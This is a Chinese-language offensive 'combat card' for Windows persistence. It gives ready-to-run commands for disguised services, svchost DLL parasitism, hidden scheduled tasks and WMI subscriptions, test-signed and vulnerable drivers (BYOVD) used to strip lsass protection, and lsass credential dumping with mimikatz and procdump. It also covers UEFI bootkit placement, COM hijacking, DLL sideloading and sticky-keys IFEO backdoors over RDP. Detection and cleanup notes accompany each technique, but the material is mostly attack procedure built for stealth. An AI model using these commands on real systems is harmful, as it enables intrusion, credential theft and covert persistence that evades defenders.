# PERSISTENCE-WIN-KERNEL — Windows 服务层/内核层持久化 + 跨平台 作战卡
> **本卡定位**：承接 `PERSISTENCE-WIN-LINUX.md` 的用户层（Run/RunOnce/启动目录），只写"更高一层"的落地：服务层（5）→ 内核与引导层（4）→ 其他 Windows 机制（4）→ 跨平台钩子（3）→ 隐藏加固 → 检测对照 → 选型。
> **本卡定位**：每条七件套——完整命令 / 所需权限 / 触发时机 / 检测点（事件ID + 注册表或文件路径）/ 清理命令。命令默认 `cmd.exe`，标 `PS>` 为 PowerShell，标 `bash` 为 Git Bash/Linux。
> **本卡定位**：分界是 `SeLoadDriverPrivilege`——过线后不随改密/补丁失效，多数 EDR 的注册表监控也看不到，但加载瞬间必留 7045 与 Sysmon 6，所以压缩暴露窗口与清理同等重要。
## 一、服务层（5 种）
共性：写入点在 `HKLM\SYSTEM\CurrentControlSet\Services\`，由 `services.exe` 拉起，早于用户登录；配置错会拖慢或阻断启动——先用 `start= demand` 验证再改 `auto`，否则自愈循环直接暴露自己。
### 1. 自建服务（exe / svchost -k / 服务 DLL）
**权限**：本地 Administrators（`SC_MANAGER_CREATE_SERVICE`）。
**触发时机**：`auto`=boot 阶段 SCM 拉起（早于所有用户态自启）；`demand`=`sc start` 或依赖触发；`delayed-auto`=boot 后约 2 分钟，时序更像正常组件。

**形态 A：独立 exe**
```bat
:: 注意 = 后必须有空格，缺空格会报 "The specified service does not exist"
sc create WinDriverHost binPath= "C:\ProgramData\Microsoft\DriverStore\wdh.exe" type= own start= delayed-auto error= normal DisplayName= "Windows Driver Host" obj= "LocalSystem" password= ""
sc failure WinDriverHost reset= 86400 actions= restart/60000/restart/120000/restart/300000
sc description WinDriverHost "Provides driver deployment and device metadata refresh for Windows."
sc start WinDriverHost & sc qc WinDriverHost
```
**形态 B：寄生 svchost 的 `-k` 组**（服务名独立、进程共享，任务管理器里是 svchost.exe）
```bat
sc create WinDeviceSvc binPath= "C:\Windows\System32\svchost.exe -k wdhgroup" type= share start= auto DisplayName= "Windows Device Host" obj= "LocalSystem"
:: 建私有分组，别污染 netsvcs（重点基线对象）
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost" /v wdhgroup /t REG_MULTI_SZ /d "WinDeviceSvc" /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\WinDeviceSvc\Parameters" /v ServiceDll /t REG_EXPAND_SZ /d "C:\ProgramData\Microsoft\DeviceSvc\devhost.dll" /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\WinDeviceSvc\Parameters" /v ServiceDllUnloadOnStop /t REG_DWORD /d 1 /f
sc start WinDeviceSvc
```
**形态 C：服务 DLL 最小实现**（编译为 `devhost.dll`）
```c
SERVICE_STATUS_HANDLE g_h; SERVICE_STATUS g_s = { SERVICE_WIN32_SHARE_PROCESS };
VOID WINAPI HandlerEx(DWORD c, DWORD e, LPVOID d, LPVOID x){ if(c==SERVICE_CONTROL_STOP){ g_s.dwCurrentState=SERVICE_STOPPED; SetServiceStatus(g_h,&g_s);} }
VOID WINAPI ServiceMain(DWORD argc, LPWSTR *argv){
  g_h = RegisterServiceCtrlHandlerExW(L"WinDeviceSvc", HandlerEx, NULL);
  g_s.dwServiceType=SERVICE_WIN32_SHARE_PROCESS; g_s.dwCurrentState=SERVICE_RUNNING;
  g_s.dwControlsAccepted=SERVICE_ACCEPT_STOP; g_s.dwCheckPoint=0; SetServiceStatus(g_h,&g_s);
  CreateThread(NULL,0,(LPTHREAD_START_ROUTINE)PayloadThread,NULL,0,NULL); }   // ServiceMain 不能阻塞
// 导出：extern "C" __declspec(dllexport) void WINAPI ServiceMain(DWORD, LPWSTR*);
// 缺 SetServiceStatus 会被 SCM 判 1053 超时；DLL 由 svchost 用 LoadLibrary+GetProcAddress("ServiceMain") 加载，
// 因此签名校验落在 svchost.exe 上——这是它比独立 exe 隐蔽的根本原因
```
**检测点**：Security 4697 / System 7045 / Sysmon 12（`Services\*` 建键）/ Sysmon 13（SetValue）/ Sysmon 1（`services.exe` 子进程 = 服务 exe）/ `HKLM\SYSTEM\CurrentControlSet\Services\<name>` 全键 / `...\Parameters\ServiceDll`。
**清理**：`sc stop WinDriverHost & sc delete WinDriverHost` + `reg delete "HKLM\SYSTEM\CurrentControlSet\Services\WinDriverHost" /f`（另一条服务与 `...\Svchost` 的 `wdhgroup` 值同样删除）+ `del /f /q` 两个落地文件。
### 2. 服务二进制路径劫持（未加引号）
**原理**：`ImagePath` 含空格未加引号时按 `C:\Program.exe` → `C:\Program Files\My.exe` → `C:\Program Files\My App\svc.exe` 依次尝试；在更靠前目录写入即以服务身份（常为 SYSTEM）执行。
**权限**：找到可写目录的权限（普通用户也可能有）+ 改服务配置的 Administrators。
```bat
:: 枚举：① wmic 粗筛（Win11 24H2 起 wmic 可能缺失，用 ② 兜底）
wmic service get name,displayname,pathname,startmode,startname | findstr /i /v "C:\\Windows\\" | findstr /i /v "\""
:: ③ 逐级查可写性（最准）：-w 可写 -u 只报非权限问题 -d 目录 -q 静默
accesschk.exe -uwdq "C:\" "C:\Program Files" "C:\Program Files\My App" -accepteula
:: 利用：C:\ 根可写 → 放 C:\Program.exe，服务重启即 SYSTEM
copy payload.exe C:\Program.exe & sc stop "MyAppSvc" & sc start "MyAppSvc"
sc config "MyAppSvc" binPath= "\"C:\Program Files\My App\svc.exe\""
```
```powershell
# ② PS> 路径含空格 + 未加引号 + LocalSystem
PS> Get-CimInstance Win32_Service | Where-Object { $_.PathName -and $_.PathName -notmatch '^"' -and $_.PathName -match '\s' -and $_.StartName -match 'LocalSystem|NT AUTHORITY' } | Select Name,StartName,PathName | fl
```
**触发时机**：服务启动（boot / 手动 / 依赖触发 / `sc failure` 自动重启）。
**检测点**：7045 / Sysmon 1（`services.exe` → `C:\Program.exe`，父子链与镜像路径不匹配是强特征）/ Sysmon 11（`C:\Program.exe` 创建）/ `...\<name>\ImagePath` 缺引号且含空格 / Autoruns 的 unquoted service path 项。
**清理**：`del /f /q C:\Program.exe` + `sc config "MyAppSvc" binPath= "\"C:\Program Files\My App\svc.exe\""` + `reg query ... /v ImagePath` 复核。
### 3. svchost 寄生（ServiceDll + 既有分组）
与 1-B 的差别：**不建新服务名**，借一个平时不启动的既有服务，把 `ServiceDll` 指向自有 DLL，再把服务名塞进 `netsvcs`——服务名与分组名都在白名单里，"未知服务名"类检测直接失效。
```bat
reg query "HKLM\SYSTEM\CurrentControlSet\Services\WpcMonSvc" /v Start
reg export "HKLM\SYSTEM\CurrentControlSet\Services\WpcMonSvc" C:\Users\Public\wpc.reg /y   :: 备份供清理
reg add "HKLM\SYSTEM\CurrentControlSet\Services\WpcMonSvc" /v Start /t REG_DWORD /d 2 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\WpcMonSvc" /v ImagePath /t REG_EXPAND_SZ /d "%SystemRoot%\system32\svchost.exe -k netsvcs -p" /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\WpcMonSvc\Parameters" /v ServiceDll /t REG_EXPAND_SZ /d "C:\ProgramData\Microsoft\Windows\Caches\wpc.dll" /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\WpcMonSvc\Parameters" /v ServiceDllUnloadOnStop /t REG_DWORD /d 1 /f
```
```powershell
# 追加进 netsvcs（REG_MULTI_SZ，别用 reg add 覆盖写坏）
PS> $k='HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost'; $v=(Get-ItemProperty $k).netsvcs
PS> if($v -notcontains 'WpcMonSvc'){Set-ItemProperty $k -Name netsvcs -Value ($v+'WpcMonSvc') -Type MultiString}
PS> Start-Service WpcMonSvc
```
**权限**：Administrators；已有 SYSTEM 时 `reg` 直写同效（SYSTEM 对上述键完全控制）。
**触发时机**：boot 阶段 svchost 按分组一次性拉起全部成员，`-p` 表示私有实例，进程名仍是 `svchost.exe`。
**检测点**：Sysmon 7（`svchost.exe` 加载 `%SystemRoot%\System32\` 之外的 DLL，单条最有效）/ Sysmon 12、13（`...\Parameters\ServiceDll` 写）/ Sysmon 1（`svchost.exe -k netsvcs` 实例数异常）/ 7045（若新建服务）/ `Get-AuthenticodeSignature` 全量核对已加载模块。
**清理**：`sc stop WpcMonSvc` → `reg import C:\Users\Public\wpc.reg`（还原 Start/ImagePath/Parameters）→ `del` DLL → PS 把 `WpcMonSvc` 从 `netsvcs` 移除。
### 4. 计划任务（五种触发器 + 隐藏 + PS 写法）
**权限**：`/ru SYSTEM` 与 `/rl HIGHEST` 需 Administrators；`/ru <当前用户>` 普通用户可建。
```bat
:: ① ONLOGON：任意用户登录即触发（/ru SYSTEM 时即开机后登录事件）
schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevSync" /tr "C:\ProgramData\Microsoft\DeviceSync\ds.exe" /sc ONLOGON /ru SYSTEM /rl HIGHEST /f
:: ② ONSTART：boot 触发，等价服务但不占服务表
schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevBoot" /tr "C:\ProgramData\Microsoft\DeviceSync\ds.exe" /sc ONSTART /delay 0000:30 /ru SYSTEM /rl HIGHEST /f
:: ③ ONIDLE：空闲 10 分钟后触发（用户与 EDR 都在忙时不动）
schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevIdle" /tr "C:\ProgramData\Microsoft\DeviceSync\ds.exe" /sc ONIDLE /i 10 /ru SYSTEM /rl HIGHEST /f
:: ④ ONEVENT：事件日志触发（例：System 7045 写入时）
schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevEvt" /tr "C:\ProgramData\Microsoft\DeviceSync\ds.exe" /sc ONEVENT /ec System /mo "*[System[EventID=7045]]" /ru SYSTEM /rl HIGHEST /f
:: ⑤ DAILY：固定时刻，最像正常运维
schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevDaily" /tr "C:\ProgramData\Microsoft\DeviceSync\ds.exe" /sc DAILY /st 03:17 /ru SYSTEM /rl HIGHEST /f
schtasks /query /tn "\Microsoft\Windows\DeviceSync\DevSync" /v /fo LIST & schtasks /run /tn "\Microsoft\Windows\DeviceSync\DevSync"
:: 隐藏：/it 只对交互式登录有效；真正从默认视图消失要 XML 里 <Hidden>true</Hidden>；导出后改 <Settings><Hidden>true</Hidden></Settings>，再用 /create /xml 重建
schtasks /query /tn "\Microsoft\Windows\DeviceSync\DevSync" /xml > C:\Users\Public\t.xml
schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevSync" /xml C:\Users\Public\t.xml /f
```
```powershell
# PS> 等价写法，一次设满"隐藏 + 电池也跑 + 错过补跑 + 不限时 + 并行"
PS> $act=New-ScheduledTaskAction -Execute "C:\ProgramData\Microsoft\DeviceSync\ds.exe" -WorkingDirectory "C:\ProgramData\Microsoft\DeviceSync"
PS> $trg=New-ScheduledTaskTrigger -AtLogOn
PS> $set=New-ScheduledTaskSettingsSet -Hidden -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -ExecutionTimeLimit (New-TimeSpan -Hours 0) -MultipleInstances Parallel
PS> $prn=New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest
PS> Register-ScheduledTask -TaskName "DevSync" -TaskPath "\Microsoft\Windows\DeviceSync\" -Action $act -Trigger $trg -Settings $set -Principal $prn -Force
# 触发器另可 -AtStartup / -Once -At 03:17 -Daily / -AtIdle；最隐蔽一档是 -ComHandler 动作（任务里没有命令行可看）
```
**触发时机**：ONLOGON=登录、ONSTART=boot、ONIDLE=空闲、ONEVENT=事件写入、DAILY=定时；`/delay` 可错开取证窗口。
**检测点**：Security 4698/4699/4700/4702 / TaskScheduler 106（注册）、200、201（动作启动）/ Sysmon 1（`taskeng.exe`、`svchost.exe` 拉起任务 exe）/ Sysmon 11（`C:\Windows\System32\Tasks\<path>`）/ `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\<path>`。
**清理**：五条 `/delete /f` + `rd /s /q C:\Windows\System32\Tasks\Microsoft\Windows\DeviceSync` + `del C:\Users\Public\t.xml`。
### 5. WMI 事件订阅（Filter + Consumer + Binding）
**原理**：`root\subscription` 三个永久对象绑定后由 `WmiPrvSE.exe` 执行命令行；**无文件、不占服务表/任务表**，常规 `Get-WmiObject` 视图看不到。
**权限**：Administrators（`root\subscription` 写 + DCOM 远程启用）。
```powershell
PS> $ns="root\subscription"
PS> $f=Set-WmiInstance -Namespace $ns -Class __EventFilter -Arguments @{Name="WinDeviceSyncFilter";EventNamespace="root\cimv2";QueryLanguage="WQL";Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}
PS> $c=Set-WmiInstance -Namespace $ns -Class CommandLineEventConsumer -Arguments @{Name="WinDeviceSyncConsumer";CommandLineTemplate="C:\Windows\System32\cmd.exe /c start /min C:\ProgramData\Microsoft\DeviceSync\ds.exe"}
PS> Set-WmiInstance -Namespace $ns -Class __FilterToConsumerBinding -Arguments @{Filter=$f;Consumer=$c}   # 这一步生效
PS> Get-WmiObject -Namespace root\subscription -Class __EventFilter | Select Name,Query
PS> Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer | Select Name,CommandLineTemplate
```
```bat
:: 等价 wmic（部分版本已退役，作兼容手段）
wmic /namespace:"\\root\subscription" path __EventFilter create Name="F2", EventNamespace="root\cimv2", QueryLanguage="WQL", Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
wmic /namespace:"\\root\subscription" path CommandLineEventConsumer create Name="C2", ExecutablePath="C:\Windows\System32\cmd.exe", CommandLineTemplate="cmd.exe /c C:\ProgramData\Microsoft\DeviceSync\ds.exe"
wmic /namespace:"\\root\subscription" path __FilterToConsumerBinding create Filter="__EventFilter.Name=\"F2\"", Consumer="CommandLineEventConsumer.Name=\"C2\""
:: MOF 编译法（一次落盘进 WMI 仓库）
:: #pragma namespace ("\\\\.\\root\\subscription")
:: instance of __EventFilter as $F { Name="F3"; EventNamespace="root\\cimv2"; QueryLanguage="WQL"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"; };
:: instance of CommandLineEventConsumer as $C { Name="C3"; CommandLineTemplate="cmd.exe /c C:\\ProgramData\\ds.exe"; };
:: instance of __FilterToConsumerBinding as $B { Filter=$F; Consumer=$C; };
mofcomp.exe ds.mof
```
**触发时机**：由 WQL 决定——定时轮询（`WITHIN n`）、进程创建（`Win32_ProcessStartTrace`）、服务状态变化（`__InstanceCreationEvent` on `Win32_Service`）、登录（`Win32_LogonSession`）；默认 60 秒粒度，适合低频回连。
**检测点**：Sysmon 19/20/21（需开 `WmiEvent`）/ `C:\Windows\System32\wbem\Repository\OBJECTS.DATA`（mtime 变化）/ Sysmon 1（`WmiPrvSE.exe` → `cmd.exe` 父进程链异常）/ 5857、5860、5861（WMI Analytic 日志）。
**清理**：三条 `Get-WmiObject -Namespace root\subscription -Class <__FilterToConsumerBinding|CommandLineEventConsumer|__EventFilter> | Where-Object {$_.Name -match 'WinDeviceSync|F2|F3'} | Remove-WmiObject`（顺序 Binding → Consumer → Filter）+ 删 `.mof`。
## 二、内核与引导层（4 种）
门槛是 `SeLoadDriverPrivilege`（管理员默认持有，UAC 未提升时不生效）。**加载必留痕**：7045 + Sysmon 6（含签名信息），所以内核层的核心不是"怎么进去"，而是签名怎么过、加载怎么解释。
### 6. 驱动加载（`type= kernel`）
**权限**：Administrators + 已提升（`whoami /priv | findstr SeLoadDriver`）；Win10 1607+ 强制 KMCS。
```bat
:: 开测试签名（需重启；右下角"测试模式"水印=明显暴露）
bcdedit /set testsigning on & bcdedit /set nointegritychecks on & shutdown /r /t 0
sc create WinDevMon type= kernel binPath= "C:\Windows\System32\drivers\windevmon.sys" start= demand error= normal
sc start WinDevMon & sc query WinDevMon & fltmc
:: 常驻化：boot 总线驱动阶段，早于多数 EDR 的用户态服务
sc config WinDevMon start= boot
```
```c
NTSTATUS DriverEntry(PDRIVER_OBJECT drv, PUNICODE_STRING reg){ drv->DriverUnload = DrvUnload; return STATUS_SUCCESS; } // 返回非0=启动失败(1275/577)
VOID DrvUnload(PDRIVER_OBJECT drv){ /* 反注册所有回调，否则卸载即蓝屏 */ }
// 常用持久钩子：PsSetCreateProcessNotifyRoutineEx / ObRegisterCallbacks / minifilter
// 编译：WDK + VS，"Kernel Mode Driver (KMDF)"；关 /INTEGRITYCHECK；签名 signtool /sign /fd sha256 /as
```
**检测点**：7045（`ServiceType: kernel mode driver`）/ Sysmon 6（`Signed`、`Signature`、`SignatureStatus`）/ Sysmon 12、13（`Services\<drv>`）/ `fltmc` 输出 / `C:\Windows\System32\drivers\` 新文件 / `bcdedit` 的 `testsigning Yes`（可直接查，也是最易被发现的开关）。
**清理**：`sc stop WinDevMon & sc delete WinDevMon` + `reg delete "HKLM\SYSTEM\CurrentControlSet\Services\WinDevMon" /f` + `del drivers\windevmon.sys` + `bcdedit /set testsigning off & bcdedit /deletevalue nointegritychecks`。
### 7. BYOVD（合法签名但带漏洞的驱动）
一纸有效签名解决 KMCS，不碰测试签名、无水印；代价是哈希/文件名已在微软易受攻击驱动清单（HVCI blocklist）与 EDR 黑名单里。

| 驱动 | 来源产品 | 漏洞 | 能力 |
|---|---|---|---|
| `RTCore64.sys` | MSI Afterburner | CVE-2019-16098 | 任意物理内存/IO、任意 MSR、任意内核地址读写 |
| `gdrv.sys` | Gigabyte App Center | CVE-2018-19320 | 任意物理内存映射、任意内核读、MSR 写 |
| `wsftprm.sys` | Topaz WS-FTP 组件 | 任意进程句柄获取（含 PPL） | 直接拿 lsass 句柄，不写内核内存 |

```bat
sc create RTCore64 type= kernel binPath= "C:\Windows\System32\drivers\RTCore64.sys" start= demand
sc start RTCore64 & sc query RTCore64
:: A mimikatz：!+ 装载 mimidrv.sys，!processprotect 改 EPROCESS.Protection
mimikatz.exe "!+" "!processprotect /process:lsass.exe /remove" "sekurlsa::logonpasswords" "!processprotect /process:lsass.exe /add" exit
:: B kdu：-prv 指定易受攻击驱动做内核映射，再 -map 自己的驱动改 Protection=0
kdu.exe -prv 22 -ps 0
kdu.exe -prv 22 -d RTCore64 -k mie
:: C PPLKiller / EDRSandblast 的 /protect 模块
PPLKiller.exe /installDriver /disablePPL /uninstallDriver
```
```powershell
# dump（PPL 去掉后管理员即可，无需 SYSTEM）
PS> .\procdump64.exe -accepteula -ma (Get-Process lsass).Id C:\Windows\Temp\l.dmp
PS> rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump (Get-Process lsass).Id C:\Windows\Temp\l.dmp full
PS> .\mimikatz.exe "sekurlsa::minidump C:\Windows\Temp\l.dmp" "sekurlsa::logonpasswords full" exit
```
**触发时机**：随手用——BYOVD 是**提权/关防护原语**而不是持久化本体；要驻留就与 1/3/4 串成"服务 + 驱动"双路径。
**检测点**：Sysmon 6（关注上述三驱动的名字/哈希）/ 7045 / Sysmon 10（`lsass.exe` 的 `PROCESS_VM_READ` 句柄请求，SourceImage 非系统进程即高置信）/ Sysmon 11（`drivers\*.sys` 落盘）/ HVCI 开启时加载被拒（3004）。
**清理**：`sc stop RTCore64 & sc delete RTCore64` + `reg delete ...\Services\RTCore64 /f` + `del drivers\RTCore64.sys` + `del C:\Windows\Temp\l.dmp`。
### 8. 内核回调（持久化 + 对抗检测两用）
不是"存活载体"，而是让载荷在相关事件必被调用的钩子，也是 EDR 自身的检测基础。

| 回调 | 注册 API | 触发点 | 用途 |
|---|---|---|---|
| 进程创建 | `PsSetCreateProcessNotifyRoutineEx` | 任何进程/线程创建 | 注入目标进程、拉起载荷、阻断工具 |
| 线程创建 | `PsSetCreateThreadNotifyRoutine` | 线程创建/退出 | 早于用户态注入 |
| 镜像加载 | `PsSetLoadImageNotifyRoutine` | DLL/驱动映射 | 侧载替换、发现 EDR 模块加载 |
| 对象回调 | `ObRegisterCallbacks` | 进程/线程句柄打开 | 剥 `PROCESS_VM_READ`，阻止他人 dump 自有载荷 |
| 注册表回调 | `CmRegisterCallbackEx` | 注册表写 | 保护自有持久化键不被删 |

**开源项目**：`EDRSandblast`（枚举并移除 `PspCreateProcessNotifyRoutine`/`PspLoadImageNotifyRoutine`/`PspCreateThreadNotifyRoutine` 与 ETW provider，顺带 bypass PPL）、`KProcessHacker`/`KSystemInformer`（`ObRegisterCallbacks` 与句柄操作的完整工程实现）、`mimidrv.sys`（进程保护开关 + 回调枚举）、`SysmonDrv`（反面样本：工业级内核回调监控）、`Blackbone`（R3 注入配合内核读写）。
**检测点**：Sysmon 6（非微软签名驱动加载）、Sysmon 7（驱动/模块异常路径）、`Get-CimInstance Win32_SystemDriver` 异常项；回调数组用户态查不到，实战靠**驱动加载事件 + 签名主体**判定。
**清理**：先反注册（`PsSetCreateProcessNotifyRoutineEx(...,FALSE)` / `ObUnRegisterCallbacks`）再卸载；顺序错必蓝屏 `DRIVER_UNLOADED_WITHOUT_CANCELLING_PENDING_OPERATIONS`。宿主侧 `sc stop <drv> & sc delete <drv>`。
### 9. Bootkit（UEFI DXE / MBR）
**两条路**：① UEFI DXE——`.efi` 塞进 ESP（`\EFI\Microsoft\Boot\`）并让 BCD 在 `bootmgr` 前加载，或刷进 SPI Flash 的 DXE 卷，加载点早于 `WindowsLoader`，Windows 侧检测全未起来；② MBR/VBR——改写 LBA0 引导代码、原 MBR 搬到别处再链式跳回，**只对 Legacy/CSM + MBR 分区有效**，UEFI+GPT 必须走 ESP/DXE。

| 项目 | 年份 | 位置 | 特点 |
|---|---|---|---|
| CosmicStrand | 2022 | SPI Flash 固件（DXE） | 刷固件卷，重装系统不清除 |
| BlackLotus | 2022 | ESP + CVE-2022-21894（Baton Drop） | 首个在开启 Secure Boot 的 Win11 上落地的公开 bootkit；禁 HVCI、降 BitLocker 防护 |
| ESPecter | 2021 | ESP（替换 `bootmgfw.efi`） | 先写 MBR 再过渡到 ESP，纯 UEFI 下可活 |

**权限**：写 ESP 需管理员（`mountvol`）；刷 SPI 需内核级/固件级写原语，通常先用 BYOVD 关 `BIOS_WE`。
```bat
mountvol Y: /S
copy /y Y:\EFI\Microsoft\Boot\bootmgfw.efi C:\Users\Public\bootmgfw.efi.bak   :: 清理回滚用
copy /y C:\payload\dxedrv.efi Y:\EFI\Microsoft\Boot\dxedrv.efi
bcdedit /enum {current} & bcdedit /set {current} path \EFI\Microsoft\Boot\bootmgfw.efi
mountvol Y: /D
```
**触发时机**：每次 boot，先于 OS。
**检测点（全在基线比对，不在事件日志）**：
```powershell
PS> Confirm-SecureBootUEFI                                                  # Secure Boot 实际状态
PS> Get-CimInstance -Namespace root\Microsoft\Windows\CI -ClassName Win32_DeviceGuard   # HVCI/VBS
bcdedit /enum all
PS> mountvol Y: /S; Get-ChildItem Y:\EFI -Recurse -File | Get-FileHash -Algorithm SHA256 | Export-Csv C:\esp-now.csv
PS> Compare-Object (Import-Csv C:\esp-base.csv) (Import-Csv C:\esp-now.csv) -Property Hash   # 与已知良好镜像 diff
PS> Get-CimInstance Win32_BIOS | Select Manufacturer,SMBIOSBIOSVersion,Version,ReleaseDate     # 固件版本/哈希
PS> tpmtool getdeviceinformation
PS> Get-CimInstance -Namespace root\CIMV2\Security\MicrosoftTpm -ClassName Win32_Tpm | Select IsEnabled,SpecVersion
```
事件侧：System 12（Kernel-General 启动）、27/32（Kernel-Boot）、1796/1801（TPM-WMI）。判定靠**"ESP 文件哈希变了但更新记录里没有对应补丁"**这类交叉验证。
**清理**：回滚 `bootmgfw.efi` 备份、删 `dxedrv.efi`、`bcdedit /set {current} path` 复原、`mountvol Y: /D`；SPI 植入无法从 OS 侧清除，必须重刷固件并校验——这是 bootkit"不可清除"属性的来源。
## 三、其他 Windows 层（4 种）
### 10. COM 劫持（HKCU 覆盖 CLSID）
**原理**：解析顺序 `HKCU\Software\Classes\CLSID` → `HKLM\...`，HKCU 写同 CLSID 的 `InprocServer32` 即覆盖全局注册，**无需管理员**；任何进程实例化该 CLSID 时都以该进程权限（含 SYSTEM/提权进程）加载 DLL。
**真实可劫持 CLSID**：`{BCDE0395-E52F-467C-8E3D-C4579291692E}` = `MMDeviceEnumerator`，被 `audiodg.exe`、浏览器、会议软件高频实例化，原实现是 `%SystemRoot%\System32\MMDevAPI.dll`；HKCU 下该键不存在，出现即异常（所以它更适合做触发链而非长期驻留）。
```bat
reg query "HKLM\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32" /ve
reg add "HKCU\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32" /ve /t REG_SZ /d "C:\Users\%USERNAME%\AppData\Local\Microsoft\MMDevApi.dll" /f
reg add "HKCU\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32" /v ThreadingModel /t REG_SZ /d "Both" /f
:: 触发：任何枚举音频设备的程序（mmsys.cpl / 会议软件）
PS> [void][System.Activator]::CreateInstance([type]::GetTypeFromCLSID('{BCDE0395-E52F-467C-8E3D-C4579291692E}'))
```
```c
// COM 服务 DLL 必须导出四个符号；载荷放 DllMain(DLL_PROCESS_ATTACH) 或 IClassFactory::CreateInstance
HRESULT __stdcall DllGetClassObject(REFCLSID, REFIID, void**);  // 返回 IClassFactory
HRESULT __stdcall DllCanUnloadNow(void);
HRESULT __stdcall DllRegisterServer(void);
HRESULT __stdcall DllUnregisterServer(void);
```
**更安静的落点**：劫持 `InprocServer32` 指向不存在 DLL 的"残留下载"CLSID，不产生覆盖冲突，与软件残留难区分（枚举：遍历 `HKLM:\Software\Classes\CLSID` 找文件不存在的 `InprocServer32`）。
**权限**：当前用户（HKCU）；HKLM 覆盖需 Administrators。
**触发时机**：宿主进程实例化该 CLSID 的时刻，粒度天然细。
**检测点**：Sysmon 12/13（`HKCU\...\CLSID\{...}\InprocServer32`，单条最有效）/ Sysmon 7（进程加载用户目录 DLL）/ HKCU 与 HKLM 的 CLSID 差异比对 / Autoruns 的 COM Hijack 页签。
**清理**：`reg delete "HKCU\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}" /f` + `del` 该 DLL。
### 11. DLL 侧载（Search Order Hijacking）
**原理**：加载 DLL 时应用目录优先（`SafeDllSearchMode` 默认下 `System32` 在后），exe 依赖的 DLL 若不在自身目录而最终从 `System32` 找到，往 exe 目录放同名 DLL 即优先加载。**签名 exe + 可写目录 = 侧载点**。
**找缺失 DLL（Process Monitor）**：过滤器四项 `Process Name is target.exe` / `Operation is CreateFile` / `Path ends with .dll` / `Result is NAME NOT FOUND`；NAME NOT FOUND 的路径 + 其后成功的 `System32` 路径 = 侧载候选对。存为 `.pmc` 复用，无人值守：
```bat
procmon.exe /AcceptEula /Quiet /Minimized /BackingFile C:\Users\Public\p.pml
:: 运行目标 exe 并操作后
procmon.exe /Terminate & procmon.exe /OpenLog C:\Users\Public\p.pml
```
```powershell
# 静态法：dumpbin 看导入表，逐个核对是否在 exe 目录缺失
PS> $exe="C:\Program Files\Vendor\app.exe"; & dumpbin.exe /dependents $exe
PS> Get-ChildItem "C:\Program Files\Vendor" -Filter *.exe -Recurse | ForEach-Object { $d=$_.DirectoryName; & dumpbin /dependents $_.FullName | Select-String '\.dll' | ForEach-Object { $n=($_.Line -split '\s+')[-1]; if($n -and -not (Test-Path (Join-Path $d $n))){ "$(Split-Path $d -Leaf) -> $n missing" } } }
```
```bat
copy /y payload_proxy.dll "C:\Program Files\Vendor\version.dll"
start "" "C:\Program Files\Vendor\app.exe"
```
**代理 DLL 要点**：用 `.def` 或 `#pragma comment(linker,"/export:GetFileVersionInfo=version.GetFileVersionInfo")` 转发原 DLL 全部导出，`DllMain` 起载荷后 `LoadLibrary` 原 DLL——宿主不崩，持久化才不会因一次崩溃暴露。
**权限**：目标目录可写（普通用户即可）。
**触发时机**：宿主 exe 每次启动（可叠加 1/3/4 让宿主开机自启）。
**检测点**：Sysmon 7（合法 exe + 非签名/用户目录 DLL，最有效）/ Sysmon 11（DLL 落到程序目录）/ `Get-AuthenticodeSignature` 全目录核对（签名主体突变）/ `KnownDlls`（`HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs` 内的名字无法侧载）。
**清理**：`del /f /q "C:\Program Files\Vendor\version.dll"` + `PS> Get-ChildItem "C:\Program Files\Vendor" -Filter *.dll | Get-AuthenticodeSignature | ? {$_.Status -ne 'Valid'}` 复核。
### 12. IFEO 调试器（配合 RDP 的完整流程）
用户层的 `sethc` 替换已在 `PERSISTENCE-WIN-LINUX.md` 覆盖；这里只给"远程 + 登录界面"链：`sethc.exe`（粘滞键）由**登录界面的 Shift×5** 触发，执行身份 SYSTEM，因此拿不到交互桌面也能起 shell。
```bat
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\osk.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
:: 让 RDP 停在登录界面：a) 无活动会话→mstsc 即登录界面 b) 有活动用户→踢回锁屏
query session & tsdiscon 1 & rundll32.exe user32.dll,LockWorkStation
:: 攻击机连入（/admin 走 console 会话，登录界面必现）
mstsc /v:10.10.10.20 /admin
:: 登录界面按 5 次 Shift → SYSTEM cmd → net user administrator NewP@ssw0rd! / net localgroup administrators svc_backup /add
